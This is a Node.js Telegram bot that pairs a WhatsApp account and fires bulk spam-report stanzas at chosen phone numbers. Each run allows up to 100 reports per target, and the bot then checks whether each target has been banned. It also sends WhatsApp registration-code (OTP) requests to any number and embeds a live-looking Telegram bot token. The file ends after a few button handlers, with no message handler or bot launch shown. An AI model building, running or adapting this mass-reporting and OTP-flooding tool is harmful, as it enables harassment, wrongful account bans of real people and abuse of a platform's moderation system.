#!/usr/bin/env node
'use strict';
/* Single-file Telegram front end for WhatsApp spam reports. Pairs by code, reports in bulk. */

const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

/* ══════════════ CONFIG ══════════════ */
const BOT_TOKEN = '9296552628:AAF6J47lR6BTukAr92f5UhOLL1c_Gw4UM9k';
const DELAY_MS = 1200;      // gap between individual reports
const MAX_BATCH = 30;       // targets per run
const MAX_REPS = 100;       // reports per target
const MAX_TOTAL = 400;      // hard ceiling per run
const ACK_MS = 2500;        // per-report ack ceiling (never awaited in the loop)
const CHECK_MS = 8000;      // ban check ceiling
const EDIT_MS = 700;        // min gap between progress edits
/* ════════════════════════════════════ */

const ROOT = __dirname;
const PKG = path.join(ROOT, 'package.json');
const NEEDED = ['telegraf', 'pino', '@whiskeysockets/baileys', 'qrcode'];

function ensureDeps() {
  if (!fs.existsSync(PKG)) {
    fs.writeFileSync(PKG, JSON.stringify({ name: 'wa-reporter-bot', private: true, main: 'index.js', dependencies: {} }, null, 2));
  }
  const missing = NEEDED.filter((m) => {
    try { require.resolve(m, { paths: [ROOT] }); return false; } catch { return true; }
  });
  if (!missing.length) return;
  const pkg = JSON.parse(fs.readFileSync(PKG, 'utf8'));
  pkg.dependencies = pkg.dependencies || {};
  for (const m of missing) pkg.dependencies[m] = m === '@whiskeysockets/baileys' ? '^6.7.18' : 'latest';
  fs.writeFileSync(PKG, JSON.stringify(pkg, null, 2));
  console.log('installing:', missing.join(', '));
  execSync('npm install --no-audit --no-fund', { cwd: ROOT, stdio: 'inherit' });
}
ensureDeps();

const pino = require('pino');
const QR = require('qrcode');
const { Telegraf, Markup } = require('telegraf');
const {
  default: makeWASocket,
  useMultiFileAuthState,
  initAuthCreds,
  fetchLatestBaileysVersion,
  Browsers,
  DisconnectReason,
} = require('@whiskeysockets/baileys');

const AUTH_ROOT = path.join(ROOT, 'auth');
const DATA = path.join(ROOT, 'data');
const STORE = path.join(DATA, 'reporters.json');
fs.mkdirSync(AUTH_ROOT, { recursive: true });
fs.mkdirSync(DATA, { recursive: true });
if (!fs.existsSync(STORE)) fs.writeFileSync(STORE, '{}');

if (process.argv.includes('--fresh')) {
  for (const d of fs.readdirSync(AUTH_ROOT)) fs.rmSync(path.join(AUTH_ROOT, d), { recursive: true, force: true });
  fs.writeFileSync(STORE, '{}');
  console.log('auth wiped');
}

const readStore = () => { try { return JSON.parse(fs.readFileSync(STORE, 'utf8')); } catch { return {}; } };
const writeStore = (o) => fs.writeFileSync(STORE, JSON.stringify(o, null, '\t'));

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const cap = (p, ms, fallback) => Promise.race([p, sleep(ms).then(() => fallback)]);

/* ── pretty text ─────────────────────────────────────────────── */
function bold(str) {
  let out = '';
  for (const ch of str) {
    const c = ch.codePointAt(0);
    if (c >= 65 && c <= 90) out += String.fromCodePoint(0x1D5D4 + c - 65);
    else if (c >= 97 && c <= 122) out += String.fromCodePoint(0x1D5EE + c - 97);
    else if (c >= 48 && c <= 57) out += String.fromCodePoint(0x1D7EC + c - 48);
    else out += ch;
  }
  return out;
}
const SC = { a: 'ᴀ', b: 'ʙ', c: 'ᴄ', d: 'ᴅ', e: 'ᴇ', f: 'ꜰ', g: 'ɢ', h: 'ʜ', i: 'ɪ', j: 'ᴊ', k: 'ᴋ', l: 'ʟ', m: 'ᴍ', n: 'ɴ', o: 'ᴏ', p: 'ᴘ', q: 'ǫ', r: 'ʀ', s: 'ꜱ', t: 'ᴛ', u: 'ᴜ', v: 'ᴠ', w: 'ᴡ', x: 'x', y: 'ʏ', z: 'ᴢ' };
const sc = (s) => String(s).toLowerCase().replace(/[a-z]/g, (c) => SC[c]);
const bar = (i, n, w = 12) => {
  const f = n ? Math.min(w, Math.round((i / n) * w)) : 0;
  return '▰'.repeat(f) + '▱'.repeat(w - f);
};
const pct = (i, n) => `${n ? Math.round((i / n) * 100) : 0}%`;
const SPIN = ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏'];
const spin = (i) => SPIN[i % SPIN.length];
const DIV = '━━━━━━━━━━━━━━━━━━';
const dot = (exists) => (exists === true ? '🟢' : exists === false ? '🔴' : '❔');
const dotLabel = (exists) => (exists === true ? 'active' : exists === false ? 'not on WhatsApp' : 'unverified');

/* ── number parsing ──────────────────────────────────────────── */
const CC = new Set(('1,7,20,27,30,31,32,33,34,36,39,40,41,43,44,45,46,47,48,49,51,52,53,54,55,56,57,58,60,61,62,63,64,65,66,81,82,84,86,90,91,92,93,94,95,98,211,212,213,216,218,220,221,222,223,224,225,226,227,228,229,230,231,232,233,234,235,236,237,238,239,240,241,242,243,244,245,246,248,249,250,251,252,253,254,255,256,257,258,260,261,262,263,264,265,266,267,268,269,290,291,297,298,299,350,351,352,353,354,355,356,357,358,359,370,371,372,373,374,375,376,377,378,379,380,381,382,383,385,386,387,389,420,421,423,500,501,502,503,504,505,506,507,508,509,590,591,592,593,594,595,596,597,598,599,670,672,673,674,675,676,677,678,679,680,681,682,683,685,686,687,688,689,690,691,692,850,852,853,855,856,880,886,960,961,962,963,964,965,966,967,968,970,971,972,973,974,975,976,977,992,993,994,995,996,998').split(','));

function normalize(raw) {
  const t = String(raw).trim();
  if (!/^\+?[\d\s\-().]+$/.test(t)) return null;
  const d = t.replace(/\D/g, '');
  if (d.length < 8 || d.length > 15) return null;
  for (const len of [3, 2, 1]) {
    const cc = d.slice(0, len);
    if (!CC.has(cc)) continue;
    if (d.length - len >= 5) return d;
  }
  return null;
}
const fmt = (d) => '+' + d;

function splitCC(digits) {
  for (const len of [3, 2, 1]) {
    const cc = digits.slice(0, len);
    if (CC.has(cc)) return { cc, rest: digits.slice(len) };
  }
  return { cc: digits.slice(0, 2), rest: digits.slice(2) };
}

/* ── state ───────────────────────────────────────────────────── */
const sessions = new Map();
const awaiting = new Map();
const pendingMode = new Map();
const pendingTargets = new Map();

/* ── sockets ─────────────────────────────────────────────────── */
let WA_VERSION = null;
async function loadVersion() {
  try {
    const { version, isLatest } = await fetchLatestBaileysVersion();
    if (Array.isArray(version) && version.length === 3) {
      WA_VERSION = version;
      if (!isLatest) console.log('using pinned WA version', version.join('.'));
    }
  } catch (e) { console.log('version fetch failed:', e.message); }
}

function baseOpts(extra = {}) {
  return {
    logger: pino({ level: 'silent' }),
    browser: Browsers.ubuntu('Chrome'),
    syncFullHistory: false,
    shouldSyncHistoryMessage: () => false,
    markOnlineOnConnect: false,
    getMessage: async () => undefined,
    keepAliveIntervalMs: 25000,
    retryRequestDelayMs: 1500,
    connectTimeoutMs: 30000,
    defaultQueryTimeoutMs: 30000,
    ...(WA_VERSION ? { version: WA_VERSION } : {}),
    ...extra,
  };
}

const waitOpen = (s, ms = 60000) => new Promise((resolve, reject) => {
  if (s.status === 'open') return resolve();
  const t = setTimeout(() => { clearInterval(tick); reject(new Error('timed out waiting for WhatsApp')); }, ms);
  const tick = setInterval(() => {
    if (s.status === 'open') { clearTimeout(t); clearInterval(tick); resolve(); }
    else if (s.status === 'dead') { clearTimeout(t); clearInterval(tick); reject(new Error('session dead')); }
  }, 500);
});

function teardown(s) {
  if (s.retryTimer) { clearTimeout(s.retryTimer); s.retryTimer = null; }
  try { s.sock?.end(undefined); } catch {}
  s.sock = null;
  if (sessions.get(s.chatId) === s) sessions.delete(s.chatId);
}

function getSession(chatId, digits, mode) {
  const prev = sessions.get(chatId);
  if (prev && prev.digits === digits) { prev.mode = mode; return prev; }
  if (prev) teardown(prev);
  const s = {
    chatId, digits, mode,
    sock: null,
    status: 'idle',
    authDir: path.join(AUTH_ROOT, digits),
    codeRequested: false,
    wasOpen: false,
    attempts: 0,
    lastQr: 0,
    qrCount: 0,
    retryTimer: null,
    connectedAt: 0,
    busy: false,
    stopFlag: false,
    lastCount: 1,
  };
  sessions.set(chatId, s);
  return s;
}

function scheduleReconnect(bot, s, delay, opts = {}) {
  if (s.retryTimer) return;
  if (sessions.get(s.chatId) !== s) return;
  s.retryTimer = setTimeout(() => {
    s.retryTimer = null;
    startSocket(bot, s, opts).catch(() => {});
  }, delay);
}

async function deadSession(bot, s) {
  s.status = 'dead';
  const { chatId } = s;
  teardown(s);
  fs.rmSync(s.authDir, { recursive: true, force: true });
  const store = readStore(); delete store[chatId]; writeStore(store);
  awaiting.delete(chatId);
  await bot.telegram.sendMessage(chatId,
    `⚠️ <b>${bold('REPORTER LOGGED OUT')}</b>\n${DIV}\nThe linked device was removed.\n\n👉 /pair to link a new one.`,
    { parse_mode: 'HTML', ...kbHome() }).catch(() => {});
}

async function connectReporter(bot, chatId, digits, mode = 'code') {
  const s = getSession(chatId, digits, mode);
  await startSocket(bot, s);
  return s;
}

async function startSocket(bot, s, { fresh = false } = {}) {
  if (sessions.get(s.chatId) !== s) return;

  if (fresh) {
    fs.rmSync(s.authDir, { recursive: true, force: true });
    s.codeRequested = false;
    s.wasOpen = false;
    s.qrCount = 0;
  }
  fs.mkdirSync(s.authDir, { recursive: true });

  if (s.sock) {
    try { s.sock.end(undefined); } catch {}
    s.sock = null;
    await sleep(400);
  }
  if (sessions.get(s.chatId) !== s) return;

  const { state, saveCreds } = await useMultiFileAuthState(s.authDir);
  const sock = makeWASocket(baseOpts({ auth: state }));
  s.sock = sock;
  s.status = 'connecting';

  sock.ev.on('creds.update', saveCreds);
  sock.ev.on('connection.update', (u) => {
    onUpdate(bot, s, sock, u).catch((e) => console.error('update handler:', e.message));
  });

  return s;
}

async function onUpdate(bot, s, sock, u) {
  const { connection, qr, lastDisconnect } = u;
  if (s.sock !== sock) return;

  if (qr && s.mode === 'code' && !sock.authState.creds.registered) {
    await maybeIssueCode(bot, s, sock);
  }

  if (qr && s.mode === 'qr') {
    const now = Date.now();
    if (now - s.lastQr < 2500 || s.qrCount >= 10) return;
    s.lastQr = now;
    s.qrCount++;
    try {
      const buf = await QR.toBuffer(qr, { width: 512, margin: 1 });
      await bot.telegram.sendPhoto(s.chatId, { source: buf }, {
        caption: [
          `🖼 <b>${bold('SCAN TO PAIR')}</b>`,
          DIV,
          `📱 Reporter <code>${fmt(s.digits)}</code>`,
          '',
          `WhatsApp → ${sc('linked devices')} → ${sc('link a device')}`,
          '',
          `▰▱▱▱▱▱▱▱▱▱ ${s.qrCount}/10`,
        ].join('\n'),
        parse_mode: 'HTML', ...kbUseCode(),
      });
    } catch (e) { console.error('qr send failed:', e.message); }
    return;
  }

  if (connection === 'open') {
    s.status = 'open';
    s.wasOpen = true;
    s.attempts = 0;
    s.codeRequested = false;
    s.qrCount = 0;
    s.connectedAt = Date.now();
    const store = readStore();
    store[s.chatId] = s.digits;
    writeStore(store);
    pendingMode.delete(s.chatId);
    awaiting.set(s.chatId, 'target');
    await bot.telegram.sendMessage(s.chatId, [
      `✅ <b>${bold('REPORTER PAIRED')}</b>`,
      DIV,
      `📱 <code>${fmt(s.digits)}</code>`,
      '',
      `🎯 Send a target in international format,`,
      `or several separated by newlines.`,
      `<code>+55 69 9377 1328</code>`,
    ].join('\n'), { parse_mode: 'HTML', ...kbReport() }).catch(() => {});
    return;
  }

  if (connection === 'close') {
    const code = lastDisconnect?.error?.output?.statusCode;
    s.status = 'closed';

    if (code === DisconnectReason.restartRequired) {
      scheduleReconnect(bot, s, 800);
      return;
    }

    if (code === DisconnectReason.loggedOut) {
      if (s.wasOpen) return deadSession(bot, s);
      s.attempts++;
      if (s.attempts <= 2) {
        s.codeRequested = false;
        scheduleReconnect(bot, s, 1500, { fresh: true });
        return;
      }
      return deadSession(bot, s);
    }

    if (code === DisconnectReason.badSession) {
      s.attempts++;
      s.codeRequested = false;
      if (s.attempts <= 3) return scheduleReconnect(bot, s, 1500, { fresh: true });
      return deadSession(bot, s);
    }

    scheduleReconnect(bot, s, Math.min(3000 * Math.max(1, s.attempts), 15000));
  }
}

/* ── pairing code ────────────────────────────────────────────── */
async function maybeIssueCode(bot, s, sock) {
  if (s.mode !== 'code' || s.codeRequested) return;
  if (sock.authState.creds.registered) return;
  s.codeRequested = true;

  let raw = null;
  for (let i = 0; i < 3 && !raw; i++) {
    try { raw = String(await sock.requestPairingCode(s.digits)); }
    catch (e) {
      if (i === 2) {
        s.mode = 'qr';
        s.codeRequested = false;
        s.qrCount = 0;
        s.lastQr = 0;
        await bot.telegram.sendMessage(s.chatId,
          `⚠️ <b>${bold('NO CODE')}</b>\n${DIV}\n${e.message}\n\n🖼 Switching to QR.`,
          { parse_mode: 'HTML' }).catch(() => {});
        return;
      }
      await sleep(1500);
    }
  }
  if (!raw) { s.codeRequested = false; return; }

  const shown = raw.length === 8 ? `${raw.slice(0, 4)}-${raw.slice(4)}` : raw;

  await bot.telegram.sendMessage(s.chatId, [
    `⌨️ <b>${bold('ENTER THIS ON THE PHONE')}</b>`,
    DIV,
    `<code>${shown}</code>`,
    DIV,
    `1️⃣ WhatsApp → Settings`,
    `2️⃣ <b>Linked devices</b> → <b>Link a device</b>`,
    `3️⃣ <b>Link with phone number instead</b>`,
    `4️⃣ Type the code`,
    '',
    `⏳ <i>Expires in ~60s — type it now.</i>`,
  ].join('\n'), { parse_mode: 'HTML', ...kbUseQr() }).catch(() => {});
}

/* ── reporting ───────────────────────────────────────────────── */
function spamNode(sock, digits, xmlns) {
  return {
    tag: 'iq',
    attrs: { id: sock.generateMessageTag(), to: 's.whatsapp.net', type: 'set', xmlns },
    content: [{ tag: 'spam', attrs: {}, content: [{ tag: 'jid', attrs: {}, content: `${digits}@s.whatsapp.net` }] }],
  };
}

/* one-way IQ: an ack is a bonus, a timeout still means it left the device */
async function sendSpam(sock, digits) {
  const attempt = async (xmlns) => {
    try { await sock.query(spamNode(sock, digits, xmlns), ACK_MS); return 'ack'; }
    catch (e) {
      if (/timed? ?out|timeout/i.test(e.message || '')) return 'sent';
      throw e;
    }
  };
  try { return await attempt('spam'); }
  catch { return await attempt('w:spam'); }
}

/* true = on WhatsApp, false = banned/unregistered, null = could not tell */
async function waExists(sock, digits) {
  try {
    const res = await sock.onWhatsApp(`${digits}@s.whatsapp.net`);
    if (!Array.isArray(res) || !res.length) return false;
    return res.some((r) => r && r.exists !== false);
  } catch (e) {
    const code = e?.output?.statusCode ?? e?.statusCode;
    if (code === 404 || /item-not-found|not found|404/i.test(e.message || '')) return false;
    return null;
  }
}

/* fire-and-forget: nothing here is awaited by the caller */
function fireReport(sock, digits, rec) {
  sendSpam(sock, digits)
    .then(() => { rec.acks++; })
    .catch((e) => {
      rec.fails++;
      if (!rec.err) rec.err = (e.message || 'failed').slice(0, 60);
    });
}

const line = (r) => {
  const reps = `×${r.acks}`;
  if (!r.acks && r.fails) return `❌ <code>${fmt(r.d)}</code> — ${r.err || 'failed'}`;
  if (r.exists === false) return `🟡 <code>${fmt(r.d)}</code> ${reps} · 🔴 not on WhatsApp`;
  if (r.exists === null) return `✅ <code>${fmt(r.d)}</code> ${reps} · ❔ unverified`;
  return `✅ <code>${fmt(r.d)}</code> ${reps} · 🟢 active`;
};

async function runReports(bot, chatId, targets, count) {
  const s = sessions.get(chatId);
  if (!s) return bot.telegram.sendMessage(chatId, '⚠️ No reporter. Send /pair first.', { parse_mode: 'HTML' });
  if (s.busy) return bot.telegram.sendMessage(chatId, '⏳ Already running. Send /status or tap 🛑 STOP.', { parse_mode: 'HTML' });

  try { await waitOpen(s); }
  catch (e) { return bot.telegram.sendMessage(chatId, `⚠️ Reporter not connected: ${e.message}`, { parse_mode: 'HTML' }); }

  s.busy = true;
  s.stopFlag = false;
  s.lastCount = count;

  const total = targets.length * count;
  const results = targets.map((d) => ({ d, acks: 0, fails: 0, exists: null, err: null }));
  let done = 0;
  let lastEdit = 0;

  const head = () => [
    `${s.stopFlag ? '⏹' : spin(done)} <b>${bold(s.stopFlag ? 'STOPPED' : 'REPORTING')}</b>`,
    `${bar(done, total)}  <b>${pct(done, total)}</b>`,
    `🎯 <b>${done}</b>/${total} reports · <code>${fmt(s.digits)}</code>`,
  ].join('\n');

  const kbd = Markup.inlineKeyboard([[Markup.button.callback('🛑 STOP', 'stop')]]);
  const status = await bot.telegram.sendMessage(chatId, head(), { parse_mode: 'HTML', ...kbd });

  const tick = async (rec, idx) => {
    if (Date.now() - lastEdit < EDIT_MS && done < total) return;
    lastEdit = Date.now();
    if (done % 5 === 0) bot.telegram.sendChatAction(chatId, 'typing').catch(() => {});
    await bot.telegram.editMessageText(chatId, status.message_id, undefined,
      `${head()}\n\n📱 <code>${fmt(rec.d)}</code>  ×${rec.acks}${rec.fails ? `  ❌${rec.fails}` : ''}`,
      { parse_mode: 'HTML', ...kbd }).catch(() => {});
  };

  outer:
  for (let ti = 0; ti < results.length; ti++) {
    const rec = results[ti];
    for (let j = 0; j < count; j++) {
      if (s.stopFlag) break outer;
      fireReport(s.sock, rec.d, rec);
      done++;
      await tick(rec, ti);
      if (done < total && !s.stopFlag) await sleep(DELAY_MS);
    }
    await sleep(600); // let the tail of this target's acks land
    rec.exists = await cap(waExists(s.sock, rec.d), CHECK_MS, null);
    await tick(rec, ti);
  }

  s.busy = false;
  const stopped = s.stopFlag;
  const sent = results.filter((r) => r.acks > 0).length;
  const dead = results.filter((r) => r.exists === false).length;
  const unknown = results.filter((r) => r.exists === null).length;
  const acks = results.reduce((a, r) => a + r.acks, 0);

  const verdict = stopped
    ? `⏹ <b>${bold('STOPPED')}</b> ${done}/${total}`
    : dead ? `⚠️ <b>${bold('DONE — SOME NOT ON WHATSAPP')}</b>`
    : `🎉 <b>${bold('ALL REPORTED')}</b>`;

  await bot.telegram.editMessageText(chatId, status.message_id, undefined, [
    verdict,
    `${bar(done, total)}  <b>${pct(done, total)}</b>`,
    DIV,
    `📤 Fired  <b>${done}</b> / ${total}`,
    `✅ Acked  <b>${acks}</b>`,
    `📱 Targets hit  <b>${sent}</b>/${results.length}`,
    `🔴 not on WhatsApp  <b>${dead}</b>${unknown ? `\n❔ unverified  <b>${unknown}</b>` : ''}`,
    '',
    results.map(line).join('\n') || '<i>nothing sent</i>',
    '',
    `🟢 active · 🔴 banned or unregistered · 🟡 reported anyway`,
    `🔇 <i>Reports are silent — "fired" is delivery to the server, not a receipt.</i>`,
  ].join('\n'), { parse_mode: 'HTML', ...kbReport() }).catch(() => {});
}

/* ── standalone ban check ────────────────────────────────────── */
async function runChecks(bot, chatId, targets) {
  const s = sessions.get(chatId);
  if (!s) return bot.telegram.sendMessage(chatId, '⚠️ No reporter. Send /pair first.', { parse_mode: 'HTML' });
  if (s.busy) return bot.telegram.sendMessage(chatId, '⏳ Already running. Send /status first.', { parse_mode: 'HTML' });

  try { await waitOpen(s); }
  catch (e) { return bot.telegram.sendMessage(chatId, `⚠️ Reporter not connected: ${e.message}`, { parse_mode: 'HTML' }); }

  s.busy = true;
  const status = await bot.telegram.sendMessage(chatId,
    `🔍 <b>${bold('CHECKING')}</b>  <code>0/${targets.length}</code>\n${bar(0, targets.length)}`, { parse_mode: 'HTML' });

  const out = [];
  for (let i = 0; i < targets.length; i++) {
    const d = targets[i];
    const exists = await cap(waExists(s.sock, d), CHECK_MS, null);
    out.push({ d, exists });
    await bot.telegram.editMessageText(chatId, status.message_id, undefined,
      `🔍 <b>${bold('CHECKING')}</b>  <code>${i + 1}/${targets.length}</code>\n${bar(i + 1, targets.length)}`,
      { parse_mode: 'HTML' }).catch(() => {});
    if (i < targets.length - 1) await sleep(600);
  }
  s.busy = false;

  const live = out.filter((r) => r.exists === true).length;
  const dead = out.filter((r) => r.exists === false).length;

  await bot.telegram.editMessageText(chatId, status.message_id, undefined, [
    `🔍 <b>${bold('CHECK COMPLETE')}</b>`,
    DIV,
    `🟢 active  <b>${live}</b>`,
    `🔴 not on WhatsApp  <b>${dead}</b>`,
    `❔ unverified  <b>${out.length - live - dead}</b>`,
    '',
    out.map((r) => `${dot(r.exists)} <code>${fmt(r.d)}</code> · ${dotLabel(r.exists)}`).join('\n'),
    '',
    `🔴 <i>means banned, deleted, or never registered — WhatsApp does not distinguish.</i>`,
  ].join('\n'), { parse_mode: 'HTML', ...kbReport() }).catch(() => {});
}

/* ── OTP request ─────────────────────────────────────────────── */
async function requestOtp(bot, chatId, digits) {
  const status = await bot.telegram.sendMessage(chatId,
    `📲 <b>${bold('REQUESTING CODE')}</b>\n${DIV}\n<code>${fmt(digits)}</code>`, { parse_mode: 'HTML' });

  let sock = null;
  try {
    sock = makeWASocket(baseOpts({
      auth: { creds: initAuthCreds(), keys: { get: async () => ({}), set: async () => {} } },
    }));

    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error('connect timeout')), 30000);
      sock.ev.on('connection.update', (u) => {
        if (u.connection === 'open') { clearTimeout(t); resolve(); }
        if (u.connection === 'close') {
          const code = u.lastDisconnect?.error?.output?.statusCode;
          if (code && code !== DisconnectReason.restartRequired) {
            clearTimeout(t); reject(new Error(`closed ${code}`));
          }
        }
      });
    });

    const { cc, rest } = splitCC(digits);
    let res;
    try {
      res = await sock.requestRegistrationCode({
        phoneNumber: fmt(digits),
        phoneNumberCountryCode: cc,
        phoneNumberNationalNumber: rest,
      });
    } catch (e) {
      if (!/mobile api/i.test(e.message)) throw e;
      await bot.telegram.editMessageText(chatId, status.message_id, undefined,
        `⚠️ <b>${bold('OTP UNAVAILABLE')}</b>\n${DIV}\nThe mobile registration API is gone.\nPairing and reporting still work.`,
        { parse_mode: 'HTML' }).catch(() => {});
      return;
    }

    const text = res?.reason === 'temporarily_unavailable'
      ? `⏳ <b>${bold('RATE LIMITED')}</b>\n${DIV}\n<code>${fmt(digits)}</code>\nretry after <b>${res.retry_after || '?'}s</b>`
      : `✅ <b>${bold('CODE REQUESTED')}</b>\n${DIV}\n<code>${fmt(digits)}</code>`;
    await bot.telegram.editMessageText(chatId, status.message_id, undefined, text, { parse_mode: 'HTML' }).catch(() => {});
  } catch (e) {
    await bot.telegram.editMessageText(chatId, status.message_id, undefined,
      `❌ <b>${bold('OTP FAILED')}</b>\n${DIV}\n<code>${e.message}</code>`, { parse_mode: 'HTML' }).catch(() => {});
  } finally {
    try { sock?.end(undefined); } catch {}
  }
}

/* ── keyboards ───────────────────────────────────────────────── */
const kbHome = () => Markup.inlineKeyboard([
  [Markup.button.callback('🔗 PAIR REPORTER', 'pair')],
  [Markup.button.callback('📡 REPORT', 'report'), Markup.button.callback('🔍 CHECK', 'check')],
  [Markup.button.callback('📊 STATUS', 'status'), Markup.button.callback('📲 OTP', 'otp')],
]);
const kbReport = () => Markup.inlineKeyboard([
  [Markup.button.callback('📡 REPORT MORE', 'report')],
  [Markup.button.callback('🔍 CHECK', 'check'), Markup.button.callback('📊 STATUS', 'status')],
  [Markup.button.callback('🚪 UNPAIR', 'unpair'), Markup.button.callback('🏠 HOME', 'home')],
]);
const kbUseQr = () => Markup.inlineKeyboard([
  [Markup.button.callback('🖼 QR INSTEAD', 'pairqr')],
  [Markup.button.callback('🏠 HOME', 'home')],
]);
const kbUseCode = () => Markup.inlineKeyboard([
  [Markup.button.callback('⌨️ CODE INSTEAD', 'paircode')],
  [Markup.button.callback('🏠 HOME', 'home')],
]);
const kbCount = (n) => {
  const rows = [[1, 2, 3].map((v) => Markup.button.callback(`${v}×`, `cnt:${v}`))];
  rows.push([5, 10, 20].map((v) => Markup.button.callback(`${v}×`, `cnt:${v}`)));
  rows.push([Markup.button.callback('✍️ custom', 'cntcustom')]);
  rows.push([Markup.button.callback('🏠 HOME', 'home')]);
  void n;
  return Markup.inlineKeyboard(rows);
};

/* ── bot ─────────────────────────────────────────────────────── */
const bot = new Telegraf(BOT_TOKEN);

const HERO = [
  `📡 <b>${bold('WHATSAPP REPORTER')}</b>`,
  DIV,
  `${sc('pair one reporter account, then send any target and it gets reported.')}`,
  '',
  `1️⃣ 🔗 Pair a reporter`,
  `2️⃣ 🎯 Send targets`,
  `3️⃣ 🔢 Pick a repeat count`,
  `4️⃣ ✅ Done`,
].join('\n');

const home = (ctx) => ctx.reply(HERO, { parse_mode: 'HTML', ...kbHome() });

bot.start(home);
bot.command('menu', home);
bot.command('pair', (ctx) => askReporter(ctx, 'code'));
bot.command('qr', (ctx) => askReporter(ctx, 'qr'));
bot.command('report', (ctx) => askTarget(ctx));
bot.command('check', (ctx) => askCheck(ctx));
bot.command('otp', (ctx) => askOtp(ctx));
bot.command('status', (ctx) => showStatus(ctx));
bot.command('who', (ctx) => showStatus(ctx));
bot.command('unpair', (ctx) => unpair(ctx));
bot.command('stop', (ctx) => stopReports(ctx));

async function askReporter(ctx, mode = 'code') {
  const chatId = String(ctx.chat.id);
  awaiting.set(chatId, 'reporter');
  pendingMode.set(chatId, mode);
  await ctx.reply([
    mode === 'qr'
      ? `🖼 <b>${bold('SEND THE REPORTER NUMBER')}</b>\n${DIV}\nYou will get a QR to scan from another device.`
      : `⌨️ <b>${bold('SEND THE REPORTER NUMBER')}</b>\n${DIV}\nYou will get a code to type into that phone.`,
    `<code>+55 69 9377 1328</code>`,
  ].join('\n'), { parse_mode: 'HTML' });
}

async function askTarget(ctx) {
  const s = sessions.get(String(ctx.chat.id));
  if (!s) return ctx.reply(`⚠️ <b>${bold('NO REPORTER')}</b>\n${DIV}\n👉 /pair first.`, { parse_mode: 'HTML', ...kbHome() });
  awaiting.set(String(ctx.chat.id), 'target');
  pendingTargets.delete(String(ctx.chat.id));
  await ctx.reply([
    `🎯 <b>${bold('SEND THE TARGET')}</b>`,
    DIV,
    `International format, one per line for bulk.`,
    `<code>+1 415 555 0132</code>`,
    '',
    `📦 max <b>${MAX_BATCH}</b> numbers per run`,
    `🔢 you pick a repeat count next`,
  ].join('\n'), { parse_mode: 'HTML' });
}

async function askCount(ctx, targets) {
  const chatId = String(ctx.chat.id);
  pendingTargets.set(chatId, targets);
  awaiting.set(chatId, 'count');
  await ctx.reply([
    `🔢 <b>${bold('HOW MANY REPORTS PER NUMBER?')}</b>`,
    DIV,
    `📦 targets: <b>${targets.length}</b>`,
    targets.slice(0, 5).map((d) => `• <code>${fmt(d)}</code>`).join('\n') + (targets.length > 5 ? `\n• …+${targets.length - 5}` : ''),
    '',
    `Pick a count or type a number 1–${MAX_REPS}.`,
    `⏱ <i>~${Math.round(targets.length * DELAY_MS / 1000)}s per 1×</i>`,
  ].join('\n'), { parse_mode: 'HTML', ...kbCount() });
}

async function askCheck(ctx) {
  const s = sessions.get(String(ctx.chat.id));
  if (!s) return ctx.reply(`⚠️ <b>${bold('NO REPORTER')}</b>\n${DIV}\n👉 /pair first.`, { parse_mode: 'HTML', ...kbHome() });
  awaiting.set(String(ctx.chat.id), 'check');
  await ctx.reply([
    `🔍 <b>${bold('SEND NUMBERS TO CHECK')}</b>`,
    DIV,
    `One per line. Nothing is reported.`,
    `<code>+1 415 555 0132</code>`,
  ].join('\n'), { parse_mode: 'HTML' });
}

async function askOtp(ctx) {
  awaiting.set(String(ctx.chat.id), 'otp');
  await ctx.reply([
    `📲 <b>${bold('SEND THE NUMBER FOR A CODE')}</b>`,
    DIV,
    `No pairing needed.`,
    `<code>+55 69 9377 1328</code>`,
  ].join('\n'), { parse_mode: 'HTML' });
}

const STATUS_ICON = { open: '🟢', connecting: '🟡', closed: '🟠', idle: '⚪', dead: '🔴' };

async function showStatus(ctx) {
  const chatId = String(ctx.chat.id);
  const s = sessions.get(chatId);
  if (!s) return ctx.reply(`ℹ️ <b>${bold('NO REPORTER')}</b>\n${DIV}\nNothing paired.`, { parse_mode: 'HTML', ...kbHome() });

  const up = s.connectedAt && s.status === 'open'
    ? (() => {
        const t = Math.floor((Date.now() - s.connectedAt) / 1000);
        const h = Math.floor(t / 3600), m = Math.floor((t % 3600) / 60), sec = t % 60;
        return [h && `${h}h`, (h || m) && `${m}m`, `${sec}s`].filter(Boolean).join(' ');
      })()
    : '—';

  await ctx.reply([
    `📊 <b>${bold('STATUS')}</b>`,
    DIV,
    `📱 <code>${fmt(s.digits)}</code>`,
    `${STATUS_ICON[s.status] || '⚪'} connection: <b>${s.status}</b>`,
    `⏱ uptime: <b>${up}</b>`,
    `📡 mode: <b>${s.mode}</b>`,
    `🔢 last count: <b>${s.lastCount}×</b>`,
    `⚙️ batch: <b>${s.busy ? 'running' : 'idle'}</b>`,
    DIV,
    `🟢 open · 🟡 connecting · 🟠 reconnecting · 🔴 dead`,
  ].join('\n'), { parse_mode: 'HTML', ...kbReport() });
}

async function stopReports(ctx) {
  const s = sessions.get(String(ctx.chat.id));
  if (!s || !s.busy) return ctx.reply('ℹ️ Nothing running.', { parse_mode: 'HTML' });
  s.stopFlag = true;
  await ctx.reply(`🛑 <b>${bold('STOPPING')}</b> — current report finishes, then it ends.`, { parse_mode: 'HTML' });
}

async function unpair(ctx) {
  const chatId = String(ctx.chat.id);
  const s = sessions.get(chatId);
  if (!s) return ctx.reply('ℹ️ Nothing paired.');
  try { await s.sock.logout(); } catch { try { s.sock.end(undefined); } catch {} }
  teardown(s);
  fs.rmSync(s.authDir, { recursive: true, force: true });
  const store = readStore(); delete store[chatId]; writeStore(store);
  awaiting.delete(chatId); pendingMode.delete(chatId); pendingTargets.delete(chatId);
  return ctx.reply(`🚪 <b>${bold('UNPAIRED')}</b>\n${DIV}\nDevice removed.`, { parse_mode: 'HTML', ...kbHome() });
}

bot.action('home', async (ctx) => { await ctx.answerCbQuery(); await home(ctx); });
bot.action('pair', async (ctx) => { await ctx.answerCbQuery(); await askReporter(ctx, 'code'); });
bot.action('pairqr', async (ctx) => { await ctx.answerCbQuery(); await askReporter(ctx, 'qr'); });
bot.action('paircode', async (ctx) => { await ctx.answerCbQuery(); await askReporter(ctx, 'code'); });
bot.action('report', async (ctx) => { await ctx.answerCbQuery(); await askTarget(ctx); });
bot.action('check', async (ctx) => { await ctx.answerCbQuery(); await askCheck(ctx); });
